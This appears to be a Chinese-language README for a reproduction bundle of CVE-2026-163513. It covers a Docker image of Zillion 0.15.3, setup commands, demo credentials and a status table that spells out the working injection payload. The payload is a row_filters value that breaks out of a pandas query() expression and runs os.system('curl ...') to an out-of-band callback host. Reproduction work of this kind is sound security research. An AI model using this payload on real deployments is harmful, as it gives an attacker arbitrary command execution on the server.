# Zillion 0.15.3 —— 复现镜像 + CVE-2026-163513 复现交付

本目录是交付根目录：一个 **Zillion 0.15.3**（PyPI 包 `zillion`）漏洞复现镜像（`role=repro`），
以及 CVE-2026-163513（`Report._apply_row_filters()` 把 row_filter 字符串值直接拼进
`pandas.DataFrame.query()` 表达式，值里的单引号可闭合字面量并注入 `@pd.io.common.os.system(...)`
在 zillion 进程内执行任意命令，CWE-95）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、`tar_sha256`/`tar_bytes`、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 漏洞报告：`REPORT-CVE-2026-163513.md`
- PoC：`poc/cve-2026-163513.py`；证据：`evidence/CVE-2026-163513.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-163513-nvd-candidates.md`（命中 2、候选 1、已选 0，无新增候选可复现）

## 镜像

- 交付镜像 tag：`zillion:0.15.3`
  - digest：`sha256:ac900541c67f9c93a9a9b8b269ef39050ccadeeb8dfd8dae50ce30aa12306063`
  - 大小：349,112,149 bytes（瘦身前 1,398,020,752 bytes，`repro-rebuild`）
  - 瘦身手段：`python:3.12-slim` 底座（对照基线用完整 `python:3.12` 基础镜像）、`pip --no-cache-dir`、
    `apt --no-install-recommends` + 同层清 `/var/lib/apt/lists`、非 root 用户运行；未裁剪任何运行时依赖。
- 交付 tar：放在项目目录**之外**的 `/home/wsl/chat/docker_tar/`（文件名 `zillion_0.15.3_w104.tar`），
  校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准（external tar，不在本目录内）：
  - `tar_sha256`：`5f9e58e734d8251e87fef5a47ab985f306bd1799000fa2a353118d98d4980372`
  - `tar_bytes`：`361201664`
- 镜像内容：`python:3.12-slim` + `pip install zillion==0.15.3 pandas==2.2.3 numpy==1.26.4` + `curl`；
  `/app/server.py` 是**最小 zillion-web 风格 HTTP harness**（demo 登录 + `POST /api/v1/warehouse/{id}/execute`
  → `Warehouse.execute(allow_partial=True, **request)`）；`/app/wh_config.json` 是本地 SQLite 示例仓库配置
  （来自 zillion 仓库 `examples/example_wh_config.json`，`connect` 改为 `sqlite:////app/data/testdb1`），
  `/app/data/testdb1` 来自仓库 `tests/testdb1`。
- 构建材料已归档到兄弟目录 `zillion_0.15.3_build/`（不在交付目录内）。
- 镜像名不含私有命名空间前缀；前缀由构建者/使用方本机决定（用下面自发现命令即可加载）。

## 导入镜像

```bash
# tar 在外部目录（如 /home/wsl/chat/docker_tar/），不在本交付目录内
docker load -i /path/to/*_w104.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^zillion:0\.15\.3$' | head -1)
echo "$IMG"          # zillion:0.15.3
sha256sum /path/to/*_w104.tar   # 与 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 对照
```

## 启动

```bash
docker run -d --name zillion-repro \
  -p 127.0.0.1:18000:8000 \
  zillion:0.15.3
# 就绪约 2–5 秒（zillion 首次导入时在 /tmp/zillion.db 建元数据表并加载 warehouse 配置）
for i in $(seq 1 30); do
  curl --noproxy '*' -s http://127.0.0.1:18000/healthz && break
  sleep 1
done
docker port zillion-repro
```

- 也可用 `docker run -P`，但 `-P` 每次重新分配随机宿主端口（需 `docker port <容器名>` 现查），且 `-P`
  会发布到宿主所有接口（安全提示见下）；建议像上面一样只绑 `127.0.0.1`。
- 容器内：`:8000` HTTP harness（非 root 用户 `appuser`，uid 10001）；SQLite 数据 `/app/data/testdb1`；
  zillion 元数据库 `/tmp/zillion.db`（镜像 ENV `ZILLION_DB_URL` 指定）。

## 配置与凭据（实验数据，仅本地复现）

- 登录（harness 的 demo 用户，**弱默认口令，仅用于本地实验**）：
  - 用户名 `demo`，口令 `demo12345`
  - 可用 `-e ZILLION_APP_USER=... -e ZILLION_APP_PASSWORD=...` 覆盖
  - `POST /api/v1/login` 返回 `{"access_token": "...", "token_type": "bearer"}`；后续请求带
    `Authorization: Bearer <token>`
- 受测 warehouse：`testwh`（路径里的 `{warehouse_id}` 不参与查询构造，仅为 zillion-web 风格路由占位）。
- 无其它服务/数据库/外网依赖（离线可跑）。

## 一键验证

```bash
curl --noproxy '*' http://127.0.0.1:18000/healthz
# -> {"status": "ok", "zillion": "0.15.3"}

# 未登录调 execute 应 401
curl --noproxy '*' -s -o /dev/null -w 'no-auth execute -> %{http_code}\n' \
  -X POST http://127.0.0.1:18000/api/v1/warehouse/testwh/execute \
  -H 'Content-Type: application/json' \
  -d '{"metrics":["revenue"],"dimensions":["partner_name"]}'

# 完整 PoC（对照 + 注入 + OOB 回调，末行 REPRO_VERDICT: PASS ...）
REPRO_NONCE=RV-localcheck-0123456789 \
  python3 poc/cve-2026-163513.py --target http://127.0.0.1:18000
```

PoC 的 OOB 回调地址默认是 Docker 默认网桥网关 `172.17.0.1`（容器内看到的宿主地址）；若容器在自定义
网络或宿主地址不同，用 `CALLBACK_HOST=<宿主在容器视角下的 IP>` 覆盖，否则 OOB 断言会失败（不会误报 PASS）。

## 已知现象

- 首次请求 / 启动时可能打印 `pkg_resources is deprecated ...` 的 `UserWarning`（`stopit` 依赖导入所致），属正常。
- 每次执行报告会跑一遍 SQLite 查询（毫秒级）；注入命令 `curl -s -m 5 ...` 的超时为 5 秒，
  若宿主回调地址不可达，该次请求会多等约 5 秒后返回正常结果但无回调（PoC 判 FAIL）。
- 容器内 harness 的登录是内存态 token（重启容器后旧 token 失效）。
- 该镜像只复刻 zillion 的库级漏洞路径（见下「边界」）；不是完整的 zillion-web 部署。

## 安全声明

- 默认口令 `demo/demo12345` 是弱口令，**仅用于本地复现**；`-p 127.0.0.1:...` 只绑本机。
- **严禁**把该镜像/容器暴露到公网或不可信网络：任何能登录的调用者都能通过 CVE-2026-163513 在容器内
  执行任意命令；即便修复了该漏洞，弱默认口令也不应对外。

## 边界（这个环境不展示什么）

- 真实 zillion-web（FastAPI + PostgreSQL/Redis + 完整 JWT/RBAC + 前端）**没有**部署；本镜像用
  最小 harness 复刻其 `POST /api/v1/warehouse/{id}/execute` 的转发语义（`wh.execute(allow_partial=True, **request)`），
  只覆盖与本 CVE 相关的调用路径。详见 `REPORT-CVE-2026-163513.md` §7。
- 只验证了受影响版本 0.15.3（`< 0.16.0` 的最后一个小版本）；0.16.0 的补丁对照是额外的人工检查，
  不随本镜像交付、也没有对应 PCAP。
- 未覆盖 MySQL/PostgreSQL/DuckDB 数据源、AdHoc 数据源、agent 问答路径及其它 row_filter 操作符/公式字段变体。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163513 | PASS | 60 | evidence/CVE-2026-163513.pcap | poc/cve-2026-163513.py | REPORT-CVE-2026-163513.md | zillion 0.15.3 POST /api/v1/warehouse/testwh/execute with row_filters value "x' or @pd.io.common.os.system(\"curl -s -m 5 http://172.17.0.1:35141/cb?n=RV-1907477495bcd3d9bff57917\") == 0 or partner_name == 'y" returned all 3 partners (control filter returned only Partner A) and the target process issued the OOB callback /cb?n=RV-1907477495bcd3d9bff57917 (nonce RV-1907477495bcd3d9bff57917); unauthenticated execute 401 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 漏洞状态表

由 `scripts/status.sh` 从 `MANIFEST.json` 生成（见上方 STATUS 区块）。
